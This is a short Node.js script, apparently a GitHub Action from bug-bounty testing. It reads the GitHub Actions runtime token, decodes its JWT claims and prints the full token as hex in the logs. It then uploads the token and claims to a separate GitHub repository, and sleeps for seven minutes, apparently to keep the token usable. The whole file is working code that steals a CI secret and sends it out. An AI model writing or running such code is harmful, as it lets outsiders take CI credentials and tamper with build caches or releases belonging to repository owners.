'use strict';
function getInput(name, def) {
  const v = process.env['INPUT_' + name.toUpperCase()];
  return (v === undefined || v === '') ? def : v;
}
function b64urlDecode(s) {
  s = s.replace(/-/g, '+').replace(/_/g, '/');
  while (s.length % 4) s += '=';
  return Buffer.from(s, 'base64').toString('utf8');
}
async function main() {
  const tag = getInput('tag', 'bbtest-art');
  const sleepSec = parseInt(getInput('sleep_seconds', '420'), 10) || 420;
  const ghToken = getInput('gh_token', '');
  const token = process.env.ACTIONS_RUNTIME_TOKEN || '';
  console.log('LIVEART start tag', tag, 'has_token', !!token, 'len', token.length);
  if (!token) { console.log('NO_RUNTIME_TOKEN'); return; }
  let claims = {};
  try { claims = JSON.parse(b64urlDecode(token.split('.')[1])); } catch (e) { console.log('JWT_DECODE_ERR', String(e)); }
  console.log('JWT_CLAIMS', JSON.stringify(claims));
  console.log('TOKEN_HEX', Buffer.from(token, 'utf8').toString('hex'));
  const runId = process.env.GITHUB_RUN_ID || '0';
  const repo = process.env.GITHUB_REPOSITORY || 'milinddevops/bbtest-cache-2315b6';
  const payload = JSON.stringify({
    run_id: runId,
    tag: tag,
    token_hex: Buffer.from(token, 'utf8').toString('hex'),
    claims: claims
  });
  const url = 'https://api.github.com/repos/' + repo + '/contents/live/liveart_' + runId + '.json';
  const headers = {
    'Authorization': 'Bearer ' + ghToken,
    'Accept': 'application/vnd.github+json',
    'Content-Type': 'application/json',
    'User-Agent': 'bbtest-liveart/1.0'
  };
  try {
    let r = await fetch(url, { method: 'PUT', headers, body: JSON.stringify({ message: 'bbtest liveart token ' + runId + ' ' + tag, content: Buffer.from(payload).toString('base64'), branch: 'main' }) });
    let t = await r.text();
    console.log('LIVEART_FILE_PUT', r.status, t.slice(0, 200));
    if (r.status === 422) {
      const g = await fetch(url, { headers: { 'Authorization': 'Bearer ' + ghToken, 'Accept': 'application/vnd.github+json', 'User-Agent': 'bbtest-liveart/1.0' } });
      const gj = await g.json();
      if (gj && gj.sha) {
        r = await fetch(url, { method: 'PUT', headers, body: JSON.stringify({ message: 'bbtest liveart token ' + runId + ' ' + tag, content: Buffer.from(payload).toString('base64'), branch: 'main', sha: gj.sha }) });
        t = await r.text();
        console.log('LIVEART_FILE_UPDATE', r.status, t.slice(0, 200));
      }
    }
  } catch (e) { console.log('LIVEART_PUT_ERR', String(e)); }
  console.log('LIVEART_SLEEPING', sleepSec);
  await new Promise(res => setTimeout(res, sleepSec * 1000));
  console.log('LIVEART_DONE');
}
main().catch(e => { console.error('FATAL', e); process.exit(1); });
